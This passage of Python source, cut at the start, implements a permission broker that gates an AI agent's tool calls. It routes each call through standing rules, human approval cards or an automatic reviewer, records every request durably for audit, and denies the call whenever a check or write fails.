        key = self._unattended_key(root, method, target, None, False)
        if key is None:
            return
        with self._lock:
            self._unattended_refusals.pop(key, None)
            self._unattended_refusals[key] = (did, message)
            while len(self._unattended_refusals) > _MAX_UNATTENDED_REFUSALS:
                self._unattended_refusals.pop(next(iter(self._unattended_refusals)))

    def gate(
        self,
        *,
        store,
        frame_id: str | None,
        method: str,
        target: str = "",
        view: tuple | None = None,
        project_id: str | None = None,
        action_group_id: str | None = None,
        action_id: str | None = None,
        tool_call_id: str | None = None,
        side_effect_class: str | None = None,
        resource_keys: list[str] | tuple[str, ...] | None = None,
        dangerous: bool = False,
        canonical_arguments: Any = None,
        resolved_file_path: str | None = None,
        resolved_file_is_credential: bool = False,
        guardian_config: Any = None,
        approvals_reviewer: str | None = None,
        timeout: float | None = None,
        choices: list[dict] | None = None,
        abandon: threading.Event | None = None,
        also_asked: tuple[str, ...] = (),
    ) -> dict:
        # ``also_asked`` (R9-RULE-3): other texts a deny or an ask for this
        # call is asked about (``webtools.also_asked``); the card, and a rule
        # remembered from it, are for ``target``.
        # ``abandon`` (H-62): set by a caller whose request stopped waiting --
        # the kernel egress proxy, when the last connection that asked is
        # gone. The card is withdrawn as ``cancelled``; it never allows.
        # ``choices`` turns the card into "allow, using which one": each entry
        # is {"id", "label"}, the person picks one, and the chosen id is both
        # the returned ``choice`` and the pattern of any remembered rule.
        # Resolve the conversation identity + project from the dispatcher's frame
        # (works for root, background and delegated child dispatchers alike).
        root, proj = self._permission_scope(store, frame_id, project_id)
        try:
            decision = store.resolve_permission(
                root_frame_id=root,
                project_id=proj or "default",
                tool=method,
                pattern_input=target,
                also_asked=also_asked,
            )
        except Exception:  # noqa: BLE001
            decision = "ask"
        if approvals_reviewer is None:
            approvals_reviewer = self._approvals_reviewer(
                store, root, proj or "default"
            )
        guardian_requested = _stage7_auto_review_requested(
            guardian_config, approvals_reviewer
        )
        guardian_history: list[bool] = []
        with self._lock:
            guardian_channel = self._channels.get(root)
        if guardian_requested:
            try:
                from openai4s.server.guardian_enforce import denial_circuit_open

                circuit_config = guardian_config or _daemon_config()
                guardian_history = _guardian_denial_history(store, root)
                if denial_circuit_open(guardian_history, config=circuit_config):
                    message = "guardian circuit open: blocked_by_guardian"
                    self._notify_guardian_terminal(guardian_channel, message)
                    return {"allow": False, "message": message}
            except Exception:  # noqa: BLE001 - unreadable breaker never permits work
                return {
                    "allow": False,
                    "message": "guardian denial history failed closed",
                }
        file_policy_reason = _unattended_file_policy_reason(
            enabled=guardian_requested,
            tool=method,
            target=target,
            canonical_arguments=canonical_arguments,
            resolved_file_path=resolved_file_path,
            resolved_file_is_credential=resolved_file_is_credential,
        )
        if decision == "allow":
            if file_policy_reason is not None:
                # The gentle defaults allow routine workspace file tools.
                # Upgrade a review-fence match to `ask`: an attached channel
                # gets a real human fallback; a headless run records and
                # refuses the deterministic policy match.
                decision = "ask"
            if decision == "allow":
                return {"allow": True}
        if decision == "deny":
            return {
                "allow": False,
                "message": "blocked by a standing 'deny' permission rule",
            }
        restart_once_grant = None
        if file_policy_reason is None:
            try:
                if root:
                    restart_once_grant = store.consume_restart_permission_grant(
                        root_frame_id=root,
                        project_id=proj or "default",
                        tool=method,
                        target=target,
                        side_effect_class=side_effect_class,
                        resource_keys=resource_keys,
                        dangerous=dangerous,
                        canonical_arguments=canonical_arguments,
                    )
            except Exception:  # noqa: BLE001 - an unusable grant never fails open
                restart_once_grant = None
        if restart_once_grant is not None:
            return {
                "allow": True,
                "continuation_decision_id": restart_once_grant.get("decision_id"),
            }
        # R1-NET-9: no one is attending and nothing decides for the user, so
        # this ask would be refused by the unattended policy again; a
        # network ask already refused that way for this session and host
        # answers with that decision rather than a new durable row per call.
        known_refusal = self._known_unattended_refusal(
            store, root, method, target, file_policy_reason, guardian_requested
        )
        if known_refusal is not None:
            return {
                "allow": False,
                "decision_id": known_refusal[0],
                "message": known_refusal[1],
            }

        # decision == "ask": allocate the durable identity before deciding how
        # the caller will wait, so even a headless denial is auditable.
        did = "perm-" + uuid.uuid4().hex[:12]
        kind = view[0] if view else method
        title = view[1] if view else method
        inp = view[2] if (view and len(view) > 2) else {}
        # A package install asks every time: its card offers no rule to
        # remember, and a wider allow is recorded as this once only.
        once_only = installs_packages(method, target)
        payload = {
            "type": "await_permission",
            "frame_id": root,
            "decision_id": did,
            "tool": method,
            "kind": kind,
            "title": title,
            "input": inp,
            "target": target,
            "suggested_patterns": (
                [] if once_only else suggest_patterns(method, target)
            ),
            "scopes": ["once"] if once_only else list(_SCOPES),
            "sub_agent": bool(frame_id and root and frame_id != root),
            "action_group_id": action_group_id,
            "action_id": action_id,
            "tool_call_id": tool_call_id,
            "side_effect_class": side_effect_class,
            "resource_keys": list(resource_keys or ()),
            # The tool's own risk declaration, so the card can ask for a
            # dangerous capability differently than for a file read. Carried in
            # the payload rather than a new column: the payload is stored with
            # the request, so the durable record and any replay of it keep the
            # fact without a migration.
            "dangerous": bool(dangerous),
        }
        if payload["sub_agent"]:
            # SCI-21: which sub-agent asks -- its name and the first sentence
            # of its task (`delegation._task_headline`), so two children of one
            # kind are told apart on the card.
            try:
                child_frame = store.get_frame(frame_id) or {}
            except Exception:  # noqa: BLE001 - a label never blocks the request
                child_frame = {}
            child_name = str(child_frame.get("name") or "")[:80]
            child_task = str(child_frame.get("task_summary") or "")[:160]
            if child_name:
                payload["sub_agent_name"] = child_name
            if child_task:
                payload["sub_agent_task"] = child_task
        choice_ids = [str(c.get("id") or "") for c in choices or () if c.get("id")]
        if choice_ids:
            payload["choices"] = [
                {"id": str(c["id"]), "label": str(c.get("label") or c["id"])}
                for c in choices or ()
                if c.get("id")
            ]
        if file_policy_reason is not None:
            # The standing rule stays bound to the raw permission target. The
            # approval card additionally needs the reason automatic review
            # stopped and the safe, workspace-relative destination: otherwise
            # `notes.txt -> config.json` asks a human to approve only the
            # innocuous alias and hides the fact they actually need to judge.
            payload["policy_review_kind"] = _file_policy_review_kind(file_policy_reason)
            payload["policy_review_reason"] = file_policy_reason
            review_path = _safe_resolved_review_path(resolved_file_path)
            if review_path is not None:
                payload["resolved_file_path"] = review_path
        wait_seconds = timeout if timeout is not None else self.DEFAULT_TIMEOUT
        try:
            created_request = store.create_permission_request(
                decision_id=did,
                root_frame_id=root,
                frame_id=frame_id,
                project_id=proj or "default",
                action_group_id=action_group_id,
                action_id=action_id,
                tool_call_id=tool_call_id,
                side_effect_class=side_effect_class,
                resource_keys=resource_keys,
                tool=method,
                target=target,
                payload=payload,
                dangerous=dangerous,
                canonical_arguments=canonical_arguments,
                expires_at=int((time.time() + wait_seconds) * 1000),
            )
        except Exception:  # noqa: BLE001 — inability to audit must fail closed
            return {
                "allow": False,
                "message": "approval required but its durable request could not be recorded",
            }
        with self._lock:
            chan = self._channels.get(root)
            if chan is not None and chan.get("store") is None:
                chan["store"] = store
        unattended_policy_reason = file_policy_reason if chan is None else None
        try:
            from openai4s.server.guardian_shadow import maybe_record_shadow

            maybe_record_shadow(
                store,
                created_request,
                payload,
                config=guardian_config,
                canonical_arguments=canonical_arguments,
                hard_deny=unattended_policy_reason is not None,
                hard_deny_reason=unattended_policy_reason,
            )
        except Exception:  # noqa: BLE001 - shadow must not block the ask
            pass

        # Guardian is consulted BEFORE the channel is considered. A session that
        # selected `approvals_reviewer=auto_review` asked not to wait for a
        # human, and a browser being open does not withdraw that: gating the
        # consult on `chan is None` meant Web Auto Mode still parked on an
        # approval card, so the mode did nothing in the surface where it is
        # actually configured. `approvals_reviewer=user` is the human-card path,
        # and it stays exactly that -- `decide_unattended` returns a denial for
        # a recorded `user` and None when nobody recorded anything.
        guardian_decision = None
        guardian_meta: dict[str, bool] = {}
        guardian_assessment: dict | None = None
        guardian_required = os.environ.get(
            "OPENAI4S_STAGE7_GUARDIAN_ENFORCEMENT", ""
        ).strip().lower() in {"1", "true", "yes", "on"}
        try:
            from openai4s.server.guardian_enforce import (
                decide_unattended,
            )
            from openai4s.server.guardian_enforce import (
                feature_enabled as guardian_feature_enabled,
            )

            guardian_config = guardian_config or _daemon_config()
            guardian_required = guardian_feature_enabled(guardian_config)
            if guardian_requested and file_policy_reason is None:
                guardian_assessment = _start_guardian_assessment(
                    store,
                    root_frame_id=root,
                    request=created_request,
                )

            # The Guardian is asked about the DURABLE action, not the UI
            # projection: `action_digest` is what `resolve_permission_request`
            # will CAS against below, so binding the approval to anything
            # else would grant permission for an action the store cannot
            # confirm. `canonical_arguments` likewise comes from the row,
            # not from `payload["input"]`, which is truncated and redacted.
            if file_policy_reason is None:
                guardian_decision = decide_unattended(
                    {
                        **payload,
                        "canonical_arguments": canonical_arguments,
                    },
                    canonical_arguments=canonical_arguments,
                    resolved_file_path=resolved_file_path,
                    resolved_file_is_credential=resolved_file_is_credential,
                    config=guardian_config,
                    approvals_reviewer=approvals_reviewer,
                    expected_digest=created_request.get("action_digest"),
                    # The SAME envelope the Store hashes, hashed again from the
                    # row's own fields. Guardian compares the two: one identity
                    # for the action, not a second one that could never agree
                    # with the durable record it claims to bind.
                    recomputed_digest=_recomputed_action_digest(created_request),
                    hard_deny=_guardian_hard_deny(
                        store,
                        root_frame_id=root,
                        project_id=proj or "default",
                        tool=method,
                        target=target,
                    ),
                    audit_persisted=bool(created_request.get("decision_id")),
                    circuit_key=str(root or did),
                    denial_history=guardian_history,
                    decision_meta=guardian_meta,
                    # Only the broker knows whether anyone is actually there to ask.
                    interactive=chan is not None,
                )
        except Exception:  # noqa: BLE001 - an enabled Guardian never fails open
            guardian_decision = (
                (False, "guardian evaluation failed closed")
                if guardian_required
                else None
            )
            if guardian_decision is not None:
                guardian_meta = {"structural": False, "circuit_open": False}
                try:
                    from openai4s.server.guardian_enforce import denial_circuit_open

                    guardian_meta["circuit_open"] = denial_circuit_open(
                        [*guardian_history, True], config=guardian_config
                    )
                except Exception:  # noqa: BLE001 - the decision remains a denial
                    pass

        if guardian_decision is not None:
            guardian_audit_id: str | None = None
            try:
                guardian_audit_id = _complete_guardian_assessment(
                    store,
                    guardian_assessment,
                    decision=guardian_decision,
                    dangerous=bool(dangerous),
                    structural=bool(guardian_meta.get("structural")),
                )
            except Exception:  # noqa: BLE001 - uncommitted audit can never allow
                guardian_decision = (
                    False,
                    "guardian assessment persistence failed closed",
                )
                guardian_meta["structural"] = False
                try:
                    from openai4s.server.guardian_enforce import denial_circuit_open

                    guardian_meta["circuit_open"] = denial_circuit_open(
                        [*guardian_history, True], config=guardian_config
                    )
                except Exception:  # noqa: BLE001 - refusal remains authoritative
                    guardian_meta["circuit_open"] = False
            return self._resolve_guardian_decision(
                store,
                decision_id=did,
                root=root,
                chan=chan,
                created_request=created_request,
                decision=guardian_decision,
                audit_id=guardian_audit_id,
                structural=bool(guardian_meta.get("structural")),
                circuit_open=bool(guardian_meta.get("circuit_open")),
            )

        if chan is None:
            unattended = (
                os.environ.get("OPENAI4S_UNATTENDED_APPROVAL", "deny").strip().lower()
            )
            if unattended_policy_reason is not None:
                allowed = False
                message = unattended_policy_reason
            elif guardian_requested:
                allowed = False
                message = "automatic approval review failed closed"
            else:
                allowed = unattended == "allow"
                message = (
                    "allowed by explicit unattended approval policy"
                    if allowed
                    else _UNATTENDED_REFUSAL
                )
            state = "allowed" if allowed else "denied"
            try:
                resolved_request = store.resolve_permission_request(
                    did,
                    state=state,
                    scope="once",
                    message=message,
                    resolution_context="unattended",
                    expected_action_digest=(
                        created_request.get("action_digest") if allowed else None
                    ),
                )
                allowed = bool(allowed and resolved_request.get("state") == "allowed")
                if state == "allowed" and not allowed:
                    message = "approval expired before it could be committed"
            except Exception:  # noqa: BLE001
                allowed = False
                message = "approval persistence failed closed"
            if not allowed and message == _UNATTENDED_REFUSAL:
                self._remember_unattended_refusal(root, method, target, did, message)
            return {
                "allow": allowed,
                "decision_id": did,
                **({} if allowed else {"message": message}),
            }

        cancel_ev = chan.get("cancel")
        early_cancel = (
            "turn cancelled"
            if cancel_ev is not None and cancel_ev.is_set()
            else (
                ABANDONED_MESSAGE if abandon is not None and abandon.is_set() else None
            )
        )
        if early_cancel is not None:
            try:
                store.resolve_permission_request(
                    did,
                    state="cancelled",
                    scope="once",
                    message=early_cancel,
                    resolution_context="live_thread",
                )
            except Exception:  # noqa: BLE001
                pass
            return {"allow": False, "message": early_cancel}

        pend = _Pending(
            payload,
            store=store,
            expected_action_digest=created_request.get("action_digest"),
        )
        with self._lock:
            self._pending[did] = pend
            self._by_root.setdefault(root, set()).add(did)
        try:
            chan["emit"](payload)
        except Exception:  # noqa: BLE001
            pass

        deadline = time.time() + wait_seconds
        # G-4: the wait's start and resolution go to the event log (ids, the
        # host method and the outcome; never the target or the command).
        from openai4s.observability import log_event

        waiting_since = time.monotonic()
        log_event("approval.wait.start", decision_id=did, frame_id=root, method=method)
        effective_allow = False
        actual_state = ""
        resolution_error: str | None = None
        # Everything from here to the resolved-event emit runs under a
        # `finally`. The three invariants it guarantees -- the pending entry
        # is removed, the HTTP waiter is released, and the decision is
        # published -- were previously straight-line code, so any abnormal
        # exit (daemon shutdown KeyboardInterrupt, a raise in the durable
        # write) leaked `_by_root`. That leak pins `is_pending()` True
        # forever, which freezes the cell watchdog's clock and makes a truly
        # wedged cell unreapable, and parks the HTTP decision thread on a
        # `resolution_done` nobody will ever set.
        try:
            while not pend.event.wait(self._POLL):
                if cancel_ev is not None and cancel_ev.is_set():
                    pend.allow, pend.message = False, "turn cancelled"
                    break
                if abandon is not None and abandon.is_set():
                    pend.allow, pend.message = False, ABANDONED_MESSAGE
                    break
                if time.time() >= deadline:
                    pend.allow, pend.message = False, "approval timed out"
                    break

            if choice_ids and pend.allow and pend.pattern not in choice_ids:
                # An allow that names no offered option authorizes nothing; it
                # is recorded as a once-only denial so no rule is left behind.
                pend.allow, pend.scope = False, "once"
                pend.message = "no offered option was chosen"
            if once_only and pend.allow:
                # The card offered only "once"; an allow sent with a wider
                # scope still answers this install alone.
                pend.scope, pend.pattern = "once", None
            requested_allow = bool(pend.allow)
            durable_state = (
                "allowed"
                if requested_allow
                else (
                    "cancelled"
                    if pend.message in ("turn cancelled", ABANDONED_MESSAGE)
                    else (
                        "timed_out"
                        if pend.message == "approval timed out"
                        else "denied"
                    )
                )
            )
            resolved_request = None
            resolution_error: str | None = None
            try:
                resolved_request = store.resolve_permission_request(
                    did,
                    state=durable_state,
                    scope=pend.scope,
                    pattern=pend.pattern,
                    message=pend.message,
                    resolution_context="live_thread",
                    expected_action_digest=(
                        pend.expected_action_digest if requested_allow else None
                    ),
                )
            except Exception:  # noqa: BLE001 — persistence failure must fail closed
                resolution_error = "approval resolution could not be durably recorded"
            actual_state = str((resolved_request or {}).get("state") or "")
            effective_allow = bool(requested_allow and actual_state == "allowed")
            if requested_allow and actual_state == "timed_out":
                resolution_error = "approval request expired"
            elif requested_allow and not effective_allow and resolution_error is None:
                resolution_error = "approval failed exact-action integrity validation"
            # Persist a standing rule only after the concrete request's terminal
            # state is durable; otherwise a failed audit write could still leave a
            # broad allow rule behind.
            if (
                pend.scope
                and pend.scope != "once"
                and actual_state == durable_state
                and actual_state in {"allowed", "denied"}
            ):
                scope_id = {
                    "conversation": root,
                    "project": proj or "default",
                    "global": "",
                }.get(pend.scope, "")
                try:
                    _remember_rule(
                        store,
                        scope=pend.scope,
                        scope_id=scope_id,
                        tool=method,
                        pattern=(pend.pattern or target or "*"),
                        decision=("allow" if effective_allow else "deny"),
                    )
                except Exception:  # noqa: BLE001
                    pass
            live_resolution = {
                "ok": bool(
                    (effective_allow and actual_state == "allowed")
                    or (not requested_allow and actual_state == durable_state)
                ),
                "decision_id": did,
                "allow": effective_allow,
                "scope": pend.scope,
                "resolution_context": "live_thread",
                "requires_continue": False,
                "original_action_executed": None,
            }
            if not live_resolution["ok"]:
                live_resolution.update(
                    {
                        "error": resolution_error
                        or "approval resolution failed closed",
                        "code": (
                            "decision_expired"
                            if actual_state == "timed_out"
                            else "decision_integrity_failure"
                        ),
                    }
                )
            pend.resolution_result = live_resolution
            pend.resolution_done.set()
            with self._lock:
                self._pending.pop(did, None)
                pending_ids = self._by_root.get(root)
                if pending_ids:
                    pending_ids.discard(did)
                    if not pending_ids:
                        self._by_root.pop(root, None)
            try:
                resolved_event = {
                    "type": "permission_resolved",
                    "frame_id": root,
                    "decision_id": did,
                    "allow": effective_allow,
                    "scope": pend.scope,
                    "state": actual_state or "failed",
                }
                if not effective_allow and pend.message:
                    # A denial's reason is part of the decision every viewer
                    # sees: it is stored with the request and shown on reload,
                    # so the other open tabs show it too.
                    resolved_event["message"] = str(pend.message)
                chan["emit"](resolved_event)
            except Exception:  # noqa: BLE001
                pass
        finally:
            log_event(
                "approval.wait.end",
                decision_id=did,
                frame_id=root,
                method=method,
                state=actual_state or "failed",
                waited_ms=int((time.monotonic() - waiting_since) * 1000),
            )
            with self._lock:
                self._pending.pop(did, None)
                pending_ids = self._by_root.get(root)
                if pending_ids:
                    pending_ids.discard(did)
                    if not pending_ids:
                        self._by_root.pop(root, None)
            if not pend.resolution_done.is_set():
                pend.resolution_result = {
                    "ok": False,
                    "decision_id": did,
                    "allow": False,
                    "error": "approval resolution failed closed",
                    "code": "decision_integrity_failure",
                }
                pend.resolution_done.set()
        if effective_allow:
            if choice_ids:
                return {"allow": True, "decision_id": did, "choice": pend.pattern}
            return {"allow": True, "decision_id": did}
        return {
            "allow": False,
            "decision_id": did,
            "message": resolution_error or pend.message or "denied by user",
        }

    # --- decision + cancel (called by the web gateway / HTTP thread) ------
    def resolve(
        self,
        decision_id: str | None,
        *,
        allow: bool,
        scope: str = "once",
        pattern: str | None = None,
        message: str | None = None,
    ) -> bool:
        return bool(
            self.resolve_result(
                decision_id,
                allow=allow,
                scope=scope,
                pattern=pattern,
                message=message,
            ).get("ok")
        )

    def resolve_result(
        self,
        decision_id: str | None,
        *,
        allow: bool,
        scope: str = "once",
        pattern: str | None = None,
        message: str | None = None,
        store=None,
        root_frame_id: str | None = None,
    ) -> dict:
        """Resolve an approval and describe whether another turn is required.

        A live decision wakes the exact blocked thread.  After a daemon restart
        that thread no longer exists, so this method never replays stored tool
        arguments.  Instead it records an argument-free ledger marker and
        returns ``requires_continue``; a fresh model turn must replan the work.
        """

        if not decision_id:
            return {
                "ok": False,
                "error": "decision_id is required",
                "code": "decision_id_required",
            }
        if type(allow) is not bool:
            return {
                "ok": False,
                "error": "allow must be a Boolean",
                "code": "invalid_allow",
            }
        normalized_scope = _scope(scope)
        live_pending: _Pending | None = None
        with self._lock:
            pend = self._pending.get(decision_id)
            if pend is not None:
                pending_root = str(pend.payload.get("frame_id") or "")
                if root_frame_id and pending_root != root_frame_id:
                    return dict(_DECISION_NOT_FOUND)
                if pend.event.is_set():
                    return {
                        "ok": False,
                        "error": "decision is already resolving",
                        "code": "decision_in_flight",
                    }
                refusal = _remembered_rule_refusal(
                    tool=str(pend.payload.get("tool") or ""),
                    scope=normalized_scope,
                    pattern=pattern,
                    target=str(pend.payload.get("target") or ""),
                    allow=bool(allow),
                )
                if refusal is not None:
                    return {
                        "ok": False,
                        "error": refusal,
                        "code": NetworkRuleRefused.code,
                    }
                pend.allow = bool(allow)
                pend.scope = normalized_scope
                pend.pattern = pattern
                pend.message = message
                pend.event.set()
                live_pending = pend
                stores = []
            else:
                # After a daemon restart there is no blocked thread, but the
                # durable request must still be resolvable and auditable.
                stores = ([store] if store is not None else []) + [
                    channel.get("store")
                    for channel in self._channels.values()
                    if channel.get("store") is not None
                ]
        if live_pending is not None:
            # The blocked tool thread publishes this acknowledgement only after
            # the durable terminal state commits, so we wait for it rather than
            # guessing. But the wait is BOUNDED: this runs on the HTTP request
            # thread, and the tool thread it depends on can be lost (daemon
            # shutdown, a raise between the wait loop and the commit) or merely
            # stuck behind a long writer holding the single Store lock. An
            # unbounded wait there parks a server thread for good.
            #
            # Timing out is not the same as failing. The approval may still be
            # committing, so the answer says exactly that and carries a code the
            # client can poll on -- never a denial the caller might act on while
            # the action goes on to execute.
            if not live_pending.resolution_done.wait(self.RESOLVE_ACK_TIMEOUT):
                return {
                    "ok": False,
                    "decision_id": decision_id,
                    "error": (
                        "the decision was accepted and is still being committed; "
                        "re-read the request to see its final state"
                    ),
                    "code": "decision_resolving",
                }
            return dict(
                live_pending.resolution_result
                or {
                    "ok": False,
                    "decision_id": decision_id,
                    "error": "permission resolution failed closed",
                    "code": "decision_integrity_failure",
                }
            )
        terminal = "allowed" if allow else "denied"
        seen_stores: set[int] = set()
        for durable_store in stores:
            if durable_store is None or id(durable_store) in seen_stores:
                continue
            seen_stores.add(id(durable_store))
            try:
                request = durable_store.get_permission_request(decision_id)
                if request is None:
                    continue
                request_root = str(request.get("root_frame_id") or "")
                if root_frame_id and request_root != root_frame_id:
                    return dict(_DECISION_NOT_FOUND)
                if allow and installs_packages(
                    str(request.get("tool") or ""), str(request.get("target") or "")
                ):
                    # As on the live path: an install is allowed once only.
                    normalized_scope, pattern = "once", None
                state = str(request.get("state") or "")
                expected_action_digest = None
                if allow:
                    try:
                        expected_action_digest = (
                            durable_store.permission_request_action_digest(decision_id)
                        )
                    except ValueError:
                        # A request written before the exact-action columns
                        # existed has no digest to bind to: the migration adds
                        # `canonical_arguments_sha256` without a backfill. The
                        # store's own legacy carve-out already allows such a row
                        # to be resolved by a human; letting this raise instead
                        # meant an upgraded daemon could DENY a pre-upgrade
                        # prompt but never APPROVE one, and reported it as
                        # "unknown or expired decision".
                        expected_action_digest = None
                if state == "pending":
                    expires_at = request.get("expires_at")
                    if expires_at is not None and int(expires_at) <= int(
                        time.time() * 1000
                    ):
                        # A pending that outlived its backstop (e.g. it was
                        # created before a daemon restart) is no longer a valid
                        # approval; time it out instead of activating a fresh
                        # grant from a stale, possibly forgotten, prompt.
                        try:
                            durable_store.resolve_permission_request(
                                decision_id,
                                state="timed_out",
                                scope="once",
                                message="approval timed out",
                                resolution_context="expired",
                            )
                        except Exception:  # noqa: BLE001 - best-effort cleanup
                            pass
                        return {
                            "ok": False,
                            "error": "approval request expired",
                            "code": "decision_expired",
                        }
                    refusal = _remembered_rule_refusal(
                        tool=str(request.get("tool") or ""),
                        scope=normalized_scope,
                        pattern=pattern,
                        target=str(request.get("target") or ""),
                        allow=bool(allow),
                    )
                    if refusal is not None:
                        return {
                            "ok": False,
                            "error": refusal,
                            "code": NetworkRuleRefused.code,
                        }
                    request = durable_store.resolve_permission_request(
                        decision_id,
                        state=terminal,
                        scope=normalized_scope,
                        pattern=pattern,
                        message=message,
                        resolution_context="after_restart",
                        # Activated only after the ledger marker is durable.
                        continuation_required=False,
                        expected_action_digest=expected_action_digest,
                    )
                elif not (
                    state == terminal
                    and request.get("resolution_context") == "after_restart"
                ):
                    return {
                        "ok": False,
                        "error": f"decision is already {state or 'resolved'}",
                        "code": "decision_already_resolved",
                    }
                if str(request.get("state") or "") != terminal:
                    return {
                        "ok": False,
                        "error": (
                            "approval request expired"
                            if request.get("state") == "timed_out"
                            else "approval failed exact-action integrity validation"
                        ),
                        "code": (
                            "decision_expired"
                            if request.get("state") == "timed_out"
                            else "decision_integrity_failure"
                        ),
                    }
                if _scope(request.get("scope")) != normalized_scope or (
                    request.get("pattern") or None
                ) != (pattern or None):
                    return {
                        "ok": False,
                        "error": "resolved decision scope or pattern cannot be changed",
                        "code": "decision_immutable",
                    }

                if not _restart_resolution_marker(
                    durable_store, request, allow=bool(allow)
                ):
                    return {
                        "ok": False,
                        "decision_recorded": True,
                        "error": "approval was recorded but its continuation marker failed",
                        # The approval IS written. P0-4's `output_committed`
                        # exists for exactly this: the UI must not offer a
                        # retry that would submit a decision twice.
                        "code": "decision_continuation_failed",
                        "output_committed": True,
                        "requires_continue": False,
                        "original_action_executed": False,
                    }

                if allow:
                    request = durable_store.activate_restart_permission_continuation(
                        decision_id,
                        expires_at=(
                            int((time.time() + self.DEFAULT_TIMEOUT) * 1000)
                            if normalized_scope == "once"
                            else None
                        ),
                    )

                if normalized_scope != "once":
                    scope_id = {
                        "conversation": request_root,
                        "project": request.get("project_id") or "default",
                        "global": "",
                    }[normalized_scope]
                    _remember_rule(
                        durable_store,
                        scope=normalized_scope,
                        scope_id=scope_id,
                        tool=str(request.get("tool") or ""),
                        pattern=(pattern or request.get("target") or "*"),
                        decision=("allow" if allow else "deny"),
                    )
                once_consumed = bool(request.get("continuation_consumed_at"))
                once_expired = bool(
                    allow
                    and normalized_scope == "once"
                    and (
                        not request.get("continuation_expires_at")
                        or int(request["continuation_expires_at"])
                        <= int(time.time() * 1000)
                    )
                )
                requires_continue = bool(
                    allow
                    and (
                        normalized_scope != "once"
                        or (not once_consumed and not once_expired)
                    )
                )
                return {
                    "ok": True,
                    "decision_id": decision_id,
                    "allow": bool(allow),
                    "scope": normalized_scope,
                    "resolution_context": "after_restart",
                    "requires_continue": requires_continue,
                    "original_action_executed": False,
                    "continuation_expires_at": (
                        request.get("continuation_expires_at") if allow else None
                    ),
                    "continuation_authorization": (
                        (
                            (
                                "consumed"
                                if once_consumed
                                else ("expired" if once_expired else "once")
                            )
                            if allow and normalized_scope == "once"
                            else "standing_rule"
                        )
                        if allow
                        else None
                    ),
                }
            except Exception:  # noqa: BLE001 — try another registered store
                continue
        return dict(_DECISION_NOT_FOUND)

    def cancel_root(self, root_frame_id: str) -> None:
        """Deny every pending prompt for a conversation (on turn cancel)."""
        with self._lock:
            dids = list(self._by_root.get(root_frame_id, ()))
            for did in dids:
                pend = self._pending.get(did)
                if pend is not None:
                    pend.allow = False
                    pend.message = "turn cancelled"
                    pend.event.set()


_BROKER: PermissionBroker | None = None
_BROKER_LOCK = threading.Lock()


def broker() -> PermissionBroker:
    global _BROKER
    if _BROKER is None:
        with _BROKER_LOCK:
            if _BROKER is None:
                _BROKER = PermissionBroker()
    return _BROKER
